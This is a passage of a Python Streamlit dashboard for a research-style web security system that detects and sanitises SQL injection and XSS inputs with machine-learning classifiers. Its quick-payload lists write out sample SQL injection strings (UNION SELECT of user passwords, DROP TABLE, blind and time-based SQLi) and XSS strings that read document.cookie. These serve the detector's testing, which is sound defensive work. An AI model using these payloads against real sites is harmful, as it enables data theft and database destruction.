             "# 1. Input validation\n# 2. Parameterized queries\n# 3. html.escape()\n# 4. CSP headers\n# 5. WAF + HTTPS"),
        ]
    return {
        'agent':      'Remediation Agent (Self-Healing)',
        'capability': 'Auto-patch generation',
        'patches':    patches,
        'status':     'PATCHES_READY',
    }


# ─────────────────────────────────────────
# AGENT 6 — RESPONSE COORDINATOR
# ─────────────────────────────────────────
def response_coordinator(payload, det, prev, cln, aud, rem) -> dict:
    verdict   = det['verdict']
    action    = prev['action']
    findings  = aud['count']
    clean_safe= cln['recheck']['safe']

    if action == 'HARD_BLOCK':
        final, color = 'BLOCKED', '🔴'
    elif action == 'SANITIZE' and clean_safe:
        final, color = 'SANITIZED — SAFE', '🟡'
    elif action == 'SANITIZE' and not clean_safe:
        final, color = 'SANITIZED — RISKY', '🟠'
    elif action == 'FLAG':
        final, color = 'FLAGGED', '🟡'
    else:
        final, color = 'ALLOWED', '🟢'

    log = {
        'id':       hashlib.md5(f"{payload}{time.time()}".encode()).hexdigest()[:8].upper(),
        'time':     datetime.datetime.now().strftime('%H:%M:%S'),
        'preview':  payload[:45] + ('...' if len(payload) > 45 else ''),
        'verdict':  verdict.upper(),
        'conf':     det['confidence'],
        'action':   final,
        'findings': findings,
        'latency':  det['latency_ms'],
    }

    return {
        'agent':          'Response Coordinator',
        'final_decision': final,
        'color':          color,
        'summary': (
            f"{verdict.upper()} | conf={det['confidence']:.1f}% | "
            f"action={final} | findings={findings} | "
            f"recheck={cln['recheck']['verdict'].upper()}"
        ),
        'log': log,
        'status': final,
    }


# ─────────────────────────────────────────
# SESSION STATE
# ─────────────────────────────────────────
if 'attack_log'  not in st.session_state: st.session_state.attack_log  = []
if 'stats'       not in st.session_state: st.session_state.stats       = {'total':0,'sqli':0,'xss':0,'normal':0,'blocked':0,'sanitized':0}
if 'last_result' not in st.session_state: st.session_state.last_result = None


# ─────────────────────────────────────────
# LOAD MODEL
# ─────────────────────────────────────────
model_data = build_and_train_model()
metrics    = model_data['metrics']


# ─────────────────────────────────────────
# SIDEBAR
# ─────────────────────────────────────────
with st.sidebar:
    st.markdown("## 🛡️ Hybrid Multi-Agent\nWeb Security System")
    st.markdown("---")

    # Model info
    st.markdown("### 📊 Model Metrics")
    st.metric("Accuracy",     f"{metrics['accuracy']}%")
    st.metric("CV Mean (5-fold)", f"{metrics['cv_mean']}%",  delta=f"σ={metrics['cv_std']}")
    st.metric("Train Samples", f"{metrics['train_size']:,}")
    st.metric("Test Samples",  f"{metrics['test_size']:,}")

    # External dataset info
    ext = metrics.get('external_ds', {})
    if ext.get('loaded'):
        st.markdown("---")
        st.markdown("### 📂 Dataset Embedded")
        st.success(f"✅ {ext['total']:,} samples dari Attack_Dataset.csv")
        ec = ext.get('counts', {})
        st.write(f"🔴 SQLi: `{ec.get('sqli', 0)}`")
        st.write(f"🟡 XSS:  `{ec.get('xss', 0)}`")
        st.write(f"🟢 Normal: `{ec.get('normal', 0)}`")

    st.markdown("**5-Fold CV Scores:**")
    for i, s in enumerate(metrics['cv_scores'], 1):
        st.progress(s / 100, text=f"Fold {i}: {s}%")

    st.markdown("**ROC AUC:**")
    for cls, val in metrics['auc'].items():
        color = "🔴" if cls=='sqli' else "🟡" if cls=='xss' else "🟢"
        st.write(f"{color} {cls.upper()}: `{val}`")

    st.markdown("---")
    st.markdown("**Stack sesuai jurnal:**")
    st.code("""scikit-learn
  TfidfVectorizer
    analyzer='char'
    ngram_range=(2,4)
    max_features=15000
  RandomForest
    n_estimators=200
  VotingClassifier
    voting='soft'
xgboost
  XGBClassifier
    eval_metric='mlogloss'
    n_estimators=200
    max_depth=6
bleach (XSS sanitize)
re / html (cleaning)""", language="text")

    st.markdown("---")
    st.caption("Suharya & Anggara (2026)\nIJSECS Vol.6 No.1")


# ─────────────────────────────────────────
# MAIN HEADER
# ─────────────────────────────────────────
st.markdown("""
<div style="border-bottom:1px solid #21262d;padding-bottom:16px;margin-bottom:20px">
  <h1 style="font-family:'Syne',sans-serif;font-size:28px;margin:0;
    background:linear-gradient(135deg,#fff,#00e5ff);
    -webkit-background-clip:text;-webkit-text-fill-color:transparent">
    Hybrid Multi-Agent Web Security System
  </h1>
  <p style="font-family:'JetBrains Mono',monospace;font-size:11px;color:#8b949e;margin:6px 0 0">
    Detection · Prevention · Cleaning · Auditor · Remediation · Coordinator
  </p>
</div>
""", unsafe_allow_html=True)

# Stats row
s = st.session_state.stats
c1,c2,c3,c4,c5,c6 = st.columns(6)
c1.metric("Analyzed",  s['total'])
c2.metric("SQLi",      s['sqli'])
c3.metric("XSS",       s['xss'])
c4.metric("Normal",    s['normal'])
c5.metric("Blocked",   s['blocked'])
c6.metric("Sanitized", s['sanitized'])

st.markdown("---")

# ─────────────────────────────────────────
# INPUT SECTION
# ─────────────────────────────────────────
col_left, col_right = st.columns([1, 1.8], gap="large")

with col_left:
    st.markdown("### ⌨️ Input Payload")

    # Quick payload buttons
    st.markdown('<p class="section-label">QUICK PAYLOAD</p>', unsafe_allow_html=True)

    sqli_examples = {
        "OR 1=1":        "' OR 1=1 --",
        "UNION SELECT":  "' UNION SELECT null,username,password FROM users--",
        "SLEEP(5)":      "1' AND SLEEP(5)--",
        "DROP TABLE":    "1; DROP TABLE users--",
        "URL-encoded":   "%27 OR %271%27=%271",
        "Blind SQLi":    "' AND (SELECT SUBSTRING(username,1,1) FROM users WHERE username='admin')='a'--",
    }
    xss_examples = {
        "<script>":      "<script>alert(document.cookie)</script>",
        "onerror":       "<img src=x onerror=alert(1)>",
        "svg onload":    "<svg onload=alert(document.cookie)>",
        "ontoggle":      "<details/open/ontoggle=alert(1)>",
        "URL-encoded":   "%3Cscript%3Ealert(1)%3C%2Fscript%3E",
        "null-byte":     "<scr\x00ipt>alert(1)</script>",
    }
    normal_examples = {
        "Normal text":   "cara mendaftar beasiswa mahasiswa 2026",
        "Normal query":  "SELECT count FROM items WHERE id=42",
        "Normal name":   "Mohammad Bayu Anggara, S.Kom., M.Kom.",
    }

    with st.expander("🔴 SQLi Payloads", expanded=False):
        for label, val in sqli_examples.items():
            if st.button(label, key=f"sq_{label}"):
                st.session_state['payload_input'] = val

    with st.expander("🟡 XSS Payloads", expanded=False):
        for label, val in xss_examples.items():
            if st.button(label, key=f"xs_{label}"):
                st.session_state['payload_input'] = val

    with st.expander("🟢 Normal Input", expanded=False):
        for label, val in normal_examples.items():
            if st.button(label, key=f"nr_{label}"):
                st.session_state['payload_input'] = val

    st.markdown("")
    payload = st.text_area(
        "Payload / Input / URL Parameter",
        value=st.session_state.get('payload_input', "' OR 1=1 --"),
        height=120,
        placeholder="Ketik payload atau pilih contoh di atas...",
        key="payload_input",
    )
    context = st.selectbox(
        "Konteks Request",
        ["form", "url", "query", "html", "api"],
        format_func=lambda x: {
            "form":  "Form Input",
            "url":   "URL Parameter",
            "query": "SQL Query Builder",
            "html":  "HTML Content",
            "api":   "API Body (JSON)",
        }[x],
    )

    run = st.button("▶ RUN ALL 6 AGENTS", type="primary")


# ─────────────────────────────────────────
# ANALYSIS & RESULTS
# ─────────────────────────────────────────
with col_right:
    st.markdown("### 🤖 Agent Pipeline Results")

    if run and payload.strip():
        with st.spinner("🔍 Running 6-agent pipeline..."):
            t_total = time.time()

            det   = detection_agent(payload, model_data)
            prev  = prevention_agent(payload, det, context)
            cln   = cleaning_agent(payload, det['verdict'], model_data)
            aud   = auditor_agent(payload, det['verdict'])
            rem   = remediation_agent(det['verdict'])
            coord = response_coordinator(payload, det, prev, cln, aud, rem)
            total_ms = round((time.time() - t_total) * 1000, 2)

        # Update session state
        st.session_state.last_result = {
            'det': det, 'prev': prev, 'cln': cln,
            'aud': aud, 'rem': rem, 'coord': coord, 'total_ms': total_ms,
        }
        log = coord['log']
        st.session_state.attack_log.insert(0, log)
        if len(st.session_state.attack_log) > 50:
            st.session_state.attack_log.pop()

        st.session_state.stats['total'] += 1
        st.session_state.stats[det['verdict']] = st.session_state.stats.get(det['verdict'], 0) + 1
        if 'BLOCK' in coord['final_decision']:
            st.session_state.stats['blocked'] += 1
        elif 'SANITIZED' in coord['final_decision']:
            st.session_state.stats['sanitized'] += 1

        st.rerun()

    # Display results
    if st.session_state.last_result:
        r     = st.session_state.last_result
        det   = r['det']
        prev  = r['prev']
        cln   = r['cln']
        aud   = r['aud']
        rem   = r['rem']
        coord = r['coord']
        total_ms = r['total_ms']

        # ── Verdict banner ──
        fd = coord['final_decision']
        if 'BLOCK' in fd:
            vcls, vicon = 'verdict-danger', '🚫'
        elif fd == 'ALLOWED':
            vcls, vicon = 'verdict-safe', '✅'
        else:
            vcls, vicon = 'verdict-warn', '⚠️'

        st.markdown(f"""
        <div class="{vcls}">
          <div style="display:flex;align-items:center;gap:14px;flex-wrap:wrap">
            <div style="font-size:28px">{vicon}</div>
            <div>
              <div style="font-size:17px;font-weight:800;color:#e2e8f0">{fd}</div>
              <div style="font-family:'JetBrains Mono',monospace;font-size:11px;color:#8b949e;margin-top:3px">
                {coord['summary']}
              </div>
            </div>
            <div style="margin-left:auto;font-family:'JetBrains Mono';font-size:11px;color:#8b949e">
              Pipeline: {total_ms} ms
            </div>
          </div>
        </div>
        """, unsafe_allow_html=True)

        st.markdown("")

        # ── Pipeline progress ──
        pipeline_steps = [
            ("📥 Input",    "INPUT",                    "#00e5ff"),
            ("🔍 Detect",   det['status'],              "#ef4444" if det['status']=='THREAT' else "#10b981"),
            ("🚧 Prevent",  prev['action'],             "#ef4444" if 'BLOCK' in prev['action'] else "#f59e0b" if prev['action']!='ALLOW' else "#10b981"),
            ("🧹 Clean",    cln['status'],              "#10b981" if cln['status']=='SAFE' else "#f59e0b"),
            ("🔎 Audit",    aud['status'],              "#ef4444" if aud['status']=='VULNERABLE' else "#10b981"),
            ("🔧 Remed",    rem['status'],              "#10b981"),
            ("🎯 Coord",    fd,                         "#ef4444" if 'BLOCK' in fd else "#10b981" if fd=='ALLOWED' else "#f59e0b"),
        ]
        pipe_html = '<div style="display:flex;gap:0;align-items:center;flex-wrap:wrap;margin:8px 0 16px;row-gap:8px">'
        for i, (label, status, col) in enumerate(pipeline_steps):
            pipe_html += f"""
            <div style="display:flex;flex-direction:column;align-items:center;gap:4px;flex:1;min-width:60px">
              <div style="width:38px;height:38px;border-radius:50%;border:2px solid {col};
                background:{col}22;display:flex;align-items:center;justify-content:center;font-size:14px">
                {label.split()[0]}
              </div>
              <div style="font-family:'JetBrains Mono';font-size:8px;color:#8b949e;text-align:center">{label.split(None,1)[1]}</div>
              <div style="font-family:'JetBrains Mono';font-size:8px;color:{col};text-align:center">{status}</div>
            </div>"""
            if i < len(pipeline_steps)-1:
                pipe_html += f'<div style="width:14px;height:2px;background:#21262d;flex-shrink:0;margin-bottom:22px"></div>'
        pipe_html += '</div>'
        st.markdown(pipe_html, unsafe_allow_html=True)

        # ── TABS ──
        tabs = st.tabs([
            "🔍 Detection", "🚧 Prevention", "🧹 Cleaning",
            "🔎 Auditor", "🔧 Remediation", "🎯 Coordinator"
        ])

        # ── TAB 1: DETECTION ──
        with tabs[0]:
            st.markdown('<p class="section-label">AGENT 1 — Detection Agent</p>', unsafe_allow_html=True)
            st.markdown(f"""
            <div class="agent-box">
              <h4>🔍 {det['model']}</h4>
              <table class="kv-table">
                <tr><td>Library</td><td>scikit-learn · xgboost</td></tr>
                <tr><td>Features</td><td>{det['features']}</td></tr>
                <tr><td>Verdict</td><td><span class="badge-{det['verdict']}">{det['verdict'].upper()}</span></td></tr>
                <tr><td>Confidence</td><td>{det['confidence']:.2f}%</td></tr>
                <tr><td>Latency</td><td>{det['latency_ms']} ms</td></tr>
                <tr><td>Status</td><td>{'🔴 THREAT' if det['status']=='THREAT' else '🟢 CLEAN'}</td></tr>
              </table>
            </div>
            """, unsafe_allow_html=True)

            st.markdown('<p class="section-label">ENSEMBLE PROBABILITY SCORES</p>', unsafe_allow_html=True)
            score_data = {
                'Class':       ['SQL Injection', 'XSS', 'Normal'],
                'Probability': [det['scores']['sqli'], det['scores']['xss'], det['scores']['normal']],
                'Color':       ['#ef4444', '#f59e0b', '#10b981'],
            }
            fig = go.Figure(go.Bar(
                x=score_data['Class'],
                y=score_data['Probability'],
                marker_color=score_data['Color'],
                text=[f"{v:.2f}%" for v in score_data['Probability']],
                textposition='outside',
            ))
            fig.update_layout(
                plot_bgcolor='#0d1117', paper_bgcolor='#0d1117',
                font_color='#8b949e', font_family='JetBrains Mono',
                yaxis=dict(gridcolor='#21262d', range=[0, 105]),
                xaxis=dict(gridcolor='#21262d'),
                height=250, margin=dict(t=20,b=10,l=10,r=10),
                showlegend=False,
            )
            st.plotly_chart(fig, use_container_width=True)

            # N-gram display
            st.markdown('<p class="section-label">TOP CHARACTER N-GRAM FRAGMENTS (TF-IDF weighted)</p>', unsafe_allow_html=True)
            if det['top_ngrams']:
                ngram_df = pd.DataFrame(det['top_ngrams']).head(20)
                fig2 = go.Figure(go.Bar(
                    x=ngram_df['tfidf'],
                    y=ngram_df['ngram'],
                    orientation='h',
                    marker_color='#00e5ff',
                ))
                fig2.update_layout(
                    plot_bgcolor='#0d1117', paper_bgcolor='#0d1117',
                    font_color='#8b949e', font_family='JetBrains Mono',
                    xaxis=dict(gridcolor='#21262d'),
                    yaxis=dict(autorange='reversed', tickfont_size=10),
                    height=320, margin=dict(t=10,b=10,l=10,r=10),
                )
                st.plotly_chart(fig2, use_container_width=True)

        # ── TAB 2: PREVENTION ──
        with tabs[1]:
            st.markdown('<p class="section-label">AGENT 2 — Prevention Agent</p>', unsafe_allow_html=True)
            ac = prev['action']
            ac_color = '#ef4444' if ac=='HARD_BLOCK' else '#10b981' if ac=='ALLOW' else '#f59e0b'
            st.markdown(f"""
            <div class="agent-box">
              <h4>🚧 {prev['techniques']}</h4>
              <table class="kv-table">
                <tr><td>Action</td><td style="color:{ac_color}">{ac}</td></tr>
                <tr><td>Reason</td><td style="font-size:11px">{prev['reason']}</td></tr>
                <tr><td>WAF Rules Triggered</td><td style="color:{'#ef4444' if prev['waf_count']>0 else '#10b981'}">{prev['waf_count']}</td></tr>
              </table>
            </div>
            """, unsafe_allow_html=True)

            if prev['prep_stmt']:
                st.markdown('<p class="section-label">PREPARED STATEMENT — Parameterized Query</p>', unsafe_allow_html=True)
                st.code(prev['prep_stmt'], language='python')

            st.markdown('<p class="section-label">SECURITY RESPONSE HEADERS</p>', unsafe_allow_html=True)
            hdr_df = pd.DataFrame(list(prev['headers'].items()), columns=['Header', 'Value'])
            st.dataframe(hdr_df, use_container_width=True, hide_index=True)

            st.markdown('<p class="section-label">CONTENT SECURITY POLICY</p>', unsafe_allow_html=True)
            st.code(f"Content-Security-Policy: {prev['csp']}", language='text')

        # ── TAB 3: CLEANING ──
        with tabs[2]:
            st.markdown('<p class="section-label">AGENT 3 — Cleaning Agent</p>', unsafe_allow_html=True)
            rc_col = '#10b981' if cln['recheck']['safe'] else '#ef4444'
            st.markdown(f"""
            <div class="agent-box">
              <h4>🧹 {cln['libraries']}</h4>
              <table class="kv-table">
                <tr><td>Status</td><td style="color:{'#10b981' if cln['status']=='SAFE' else '#f59e0b'}">{cln['status']}</td></tr>
                <tr><td>Size Reduction</td><td>{cln['reduction']}%</td></tr>
                <tr><td>Re-check Verdict</td><td style="color:{rc_col}">{cln['recheck']['verdict'].upper()}</td></tr>
                <tr><td>Re-check Confidence</td><td style="color:{rc_col}">{cln['recheck']['confidence']:.2f}%</td></tr>
              </table>
            </div>
            """, unsafe_allow_html=True)

            st.markdown('<p class="section-label">SANITIZATION STEPS (Python Libraries)</p>', unsafe_allow_html=True)
            for i, (step_name, step_code, step_result) in enumerate(cln['steps'], 1):
                with st.expander(f"Step {i}: {step_name}", expanded=(i==1)):
                    st.code(step_code, language='python')
                    st.markdown(f"**Result:** `{step_result[:100]}{'...' if len(step_result)>100 else ''}`")

            st.markdown('<p class="section-label">BEFORE / AFTER</p>', unsafe_allow_html=True)
            bc1, bc2 = st.columns(2)
            with bc1:
                st.markdown("**🔴 RAW INPUT**")
                st.markdown(f'<div class="diff-box diff-before">{cln["original"]}</div>', unsafe_allow_html=True)
            with bc2:
                st.markdown("**🟢 SANITIZED OUTPUT**")
                st.markdown(f'<div class="diff-box diff-after">{cln["cleaned"] if cln["cleaned"] else "[BLOCKED]"}</div>', unsafe_allow_html=True)

        # ── TAB 4: AUDITOR ──
        with tabs[3]:
            st.markdown('<p class="section-label">AGENT 4 — Auditor Agent</p>', unsafe_allow_html=True)
            rs = aud['risk_score']
            rs_color = '#ef4444' if rs>=75 else '#f59e0b' if rs>=40 else '#10b981'
            st.markdown(f"""
            <div class="agent-box">
              <h4>🔎 {aud['scanner']}</h4>
              <table class="kv-table">
                <tr><td>Status</td><td style="color:{'#ef4444' if aud['status']=='VULNERABLE' else '#10b981'}">{aud['status']}</td></tr>
                <tr><td>Risk Score</td><td style="color:{rs_color}">{rs}/100</td></tr>
                <tr><td>Total Findings</td><td style="color:{'#ef4444' if aud['count']>0 else '#10b981'}">{aud['count']}</td></tr>
              </table>
            </div>
            """, unsafe_allow_html=True)

            # Risk gauge
            fig_g = go.Figure(go.Indicator(
                mode="gauge+number",
                value=rs,
                title={'text': "Risk Score", 'font': {'color': '#8b949e', 'family': 'JetBrains Mono'}},
                gauge={
                    'axis': {'range': [0, 100], 'tickcolor': '#8b949e'},
                    'bar': {'color': rs_color},
                    'bgcolor': '#0d1117',
                    'steps': [
                        {'range': [0, 40],  'color': '#0f2419'},
                        {'range': [40, 75], 'color': '#2a1f0a'},
                        {'range': [75, 100],'color': '#2a0f0f'},
                    ],
                },
                number={'font': {'color': rs_color, 'family': 'JetBrains Mono'}},
            ))
            fig_g.update_layout(
                paper_bgcolor='#0d1117', font_color='#8b949e',
                height=220, margin=dict(t=20,b=10,l=20,r=20)
            )
            st.plotly_chart(fig_g, use_container_width=True)

            st.markdown('<p class="section-label">SAST FINDINGS (CWE Analysis)</p>', unsafe_allow_html=True)
            if aud['findings']:
                for f in aud['findings']:
                    sev_col = '#ef4444' if f['severity']=='CRITICAL' else '#f59e0b'
                    st.markdown(f"""
                    <div class="finding-item">
                      <span style="color:{sev_col};font-family:'JetBrains Mono';font-size:10px;font-weight:700">{f['severity']}</span>
                      <span style="color:#8b949e;font-family:'JetBrains Mono';font-size:10px;margin-left:8px">{f['cwe']}</span>
                      <div style="color:#e2e8f0;font-size:12px;margin-top:4px">{f['desc']}</div>
                    </div>
                    """, unsafe_allow_html=True)
            else:
                st.markdown('<div class="finding-item"><span class="sev-clean">✅ CLEAN</span> — Tidak ada kerentanan statis ditemukan</div>', unsafe_allow_html=True)

        # ── TAB 5: REMEDIATION ──
        with tabs[4]:
            st.markdown('<p class="section-label">AGENT 5 — Remediation Agent (Self-Healing)</p>', unsafe_allow_html=True)
            st.markdown(f"""
            <div class="agent-box">
              <h4>🔧 {rem['capability']}</h4>
              <table class="kv-table">
                <tr><td>Status</td><td style="color:#10b981">{rem['status']}</td></tr>
                <tr><td>Patches Available</td><td>{len(rem['patches'])}</td></tr>
              </table>
            </div>
            """, unsafe_allow_html=True)

            st.markdown('<p class="section-label">AUTO-GENERATED CODE PATCHES</p>', unsafe_allow_html=True)
            for title, before, after in rem['patches']:
                with st.expander(f"🔧 {title}", expanded=True):
                    rc1, rc2 = st.columns(2)
                    with rc1:
                        st.markdown("**🔴 BEFORE (Vulnerable)**")
                        st.code(before, language='python')
                    with rc2:
                        st.markdown("**🟢 AFTER (Fixed)**")
                        st.code(after, language='python')

        # ── TAB 6: COORDINATOR ──
        with tabs[5]:
            st.markdown('<p class="section-label">AGENT 6 — Response Coordinator (Orchestrator)</p>', unsafe_allow_html=True)
            fd = coord['final_decision']
            fd_color = '#ef4444' if 'BLOCK' in fd else '#10b981' if fd=='ALLOWED' else '#f59e0b'
            st.markdown(f"""
            <div class="agent-box">
              <h4>🎯 CrewAI-style Multi-Agent Orchestrator</h4>
              <table class="kv-table">
                <tr><td>Final Decision</td><td style="color:{fd_color};font-size:14px">{coord['color']} {fd}</td></tr>
                <tr><td>Log ID</td><td style="color:#00e5ff">#{coord['log']['id']}</td></tr>
                <tr><td>Total Pipeline</td><td>{total_ms} ms</td></tr>
                <tr><td>Summary</td><td style="font-size:10px">{coord['summary']}</td></tr>
              </table>
            </div>
            """, unsafe_allow_html=True)

            st.markdown('<p class="section-label">AGENT PIPELINE SUMMARY</p>', unsafe_allow_html=True)
            pipeline_df = pd.DataFrame([
                {'Agent': '🔍 Detection',   'Status': det['status'],   'Model/Tool': 'RF+XGBoost VotingClassifier', 'Latency': f"{det['latency_ms']} ms"},
                {'Agent': '🚧 Prevention',  'Status': prev['action'],  'Model/Tool': 'WAF + Prepared Statements',   'Latency': '-'},
                {'Agent': '🧹 Cleaning',    'Status': cln['status'],   'Model/Tool': 'bleach · re · html.escape',   'Latency': '-'},
                {'Agent': '🔎 Auditor',     'Status': aud['status'],   'Model/Tool': 'SAST Pattern (CWE)',          'Latency': '-'},
                {'Agent': '🔧 Remediation', 'Status': rem['status'],   'Model/Tool': 'Code Patch Generator',        'Latency': '-'},
                {'Agent': '🎯 Coordinator', 'Status': fd,              'Model/Tool': 'Orchestrator Logic',          'Latency': f"{total_ms} ms"},
            ])
            st.dataframe(pipeline_df, use_container_width=True, hide_index=True)

    elif not st.session_state.last_result:
        st.markdown("""
        <div style="text-align:center;padding:60px 20px;color:#4b5563">
          <div style="font-size:40px;margin-bottom:12px">🛡️</div>
          <div style="font-family:'JetBrains Mono',monospace;font-size:13px">
            Masukkan payload dan klik <strong style="color:#00e5ff">RUN ALL 6 AGENTS</strong>
          </div>
        </div>
        """, unsafe_allow_html=True)


# ─────────────────────────────────────────
# MODEL PERFORMANCE SECTION
# ─────────────────────────────────────────
st.markdown("---")
st.markdown("### 📊 Model Performance Dashboard")

mp1, mp2, mp3 = st.columns(3)

# Confusion Matrix
with mp1:
    st.markdown("**Confusion Matrix**")
    cm = metrics['cm']
    fig_cm = px.imshow(
        cm,
        labels=dict(x="Predicted", y="Actual"),
        x=['SQLi', 'XSS', 'Normal'],
        y=['SQLi', 'XSS', 'Normal'],
        color_continuous_scale=[[0,'#0d1117'],[0.5,'#00e5ff33'],[1,'#00e5ff']],
        text_auto=True,
    )
    fig_cm.update_layout(
        paper_bgcolor='#0d1117', plot_bgcolor='#0d1117',
        font_color='#8b949e', font_family='JetBrains Mono',
        height=260, margin=dict(t=10,b=10,l=10,r=10),
        coloraxis_showscale=False,
    )
    fig_cm.update_traces(textfont_color='white', textfont_size=14)
    st.plotly_chart(fig_cm, use_container_width=True)

# CV Scores
with mp2:
    st.markdown("**5-Fold Cross Validation**")
    fig_cv = go.Figure(go.Bar(
        x=[f"Fold {i+1}" for i in range(len(metrics['cv_scores']))],
        y=metrics['cv_scores'],
        marker_color='#00e5ff',
        text=[f"{v}%" for v in metrics['cv_scores']],
        textposition='outside',
    ))
    fig_cv.add_hline(y=metrics['cv_mean'], line_dash='dash', line_color='#a78bfa',
                     annotation_text=f"Mean: {metrics['cv_mean']}%", annotation_font_color='#a78bfa')
    fig_cv.update_layout(
        paper_bgcolor='#0d1117', plot_bgcolor='#0d1117',
        font_color='#8b949e', font_family='JetBrains Mono',
        yaxis=dict(gridcolor='#21262d', range=[98, 101]),
        xaxis=dict(gridcolor='#21262d'),
        height=260, margin=dict(t=10,b=10,l=10,r=10),
    )
    st.plotly_chart(fig_cv, use_container_width=True)

# ROC AUC
with mp3:
    st.markdown("**ROC AUC Scores**")
    auc_vals = metrics['auc']
    fig_auc = go.Figure(go.Bar(
        x=list(auc_vals.keys()),
        y=list(auc_vals.values()),
        marker_color=['#ef4444', '#f59e0b', '#10b981'],
        text=[f"{v}" for v in auc_vals.values()],
        textposition='outside',
    ))
    fig_auc.update_layout(
        paper_bgcolor='#0d1117', plot_bgcolor='#0d1117',
        font_color='#8b949e', font_family='JetBrains Mono',
        yaxis=dict(gridcolor='#21262d', range=[0.95, 1.01]),
        xaxis=dict(gridcolor='#21262d'),
        height=260, margin=dict(t=10,b=10,l=10,r=10),
    )
    st.plotly_chart(fig_auc, use_container_width=True)

# Classification report
with st.expander("📋 Full Classification Report", expanded=False):
    report = metrics['report']
    rpt_rows = []
    for cls in ['SQLi', 'XSS', 'Normal']:
        if cls in report:
            r = report[cls]
            rpt_rows.append({
                'Class':     cls,
                'Precision': round(r['precision'], 4),
                'Recall':    round(r['recall'], 4),
                'F1-Score':  round(r['f1-score'], 4),
                'Support':   int(r['support']),
            })
    if rpt_rows:
        st.dataframe(pd.DataFrame(rpt_rows), use_container_width=True, hide_index=True)


# ─────────────────────────────────────────
# ATTACK LOG
# ─────────────────────────────────────────
st.markdown("---")
st.markdown("### 📋 Attack Log")

if st.session_state.attack_log:
    log_df = pd.DataFrame(st.session_state.attack_log)
    log_df.columns = ['ID', 'Time', 'Payload Preview', 'Verdict', 'Confidence', 'Action', 'Findings', 'Latency (ms)']
    st.dataframe(log_df, use_container_width=True, hide_index=True)

    if st.button("🗑️ Clear Log"):
        st.session_state.attack_log = []
        st.session_state.stats = {'total':0,'sqli':0,'xss':0,'normal':0,'blocked':0,'sanitized':0}
        st.session_state.last_result = None
        st.rerun()
else:
    st.markdown('<div style="text-align:center;padding:24px;color:#4b5563;font-family:\'JetBrains Mono\',monospace;font-size:12px">Belum ada data log</div>', unsafe_allow_html=True)

st.markdown("---")
st.markdown('<div style="text-align:center;font-family:\'JetBrains Mono\',monospace;font-size:10px;color:#4b5563">Suharya &amp; Anggara (2026) · IJSECS Vol.6 No.1 · scikit-learn · XGBoost · bleach · Streamlit</div>', unsafe_allow_html=True)
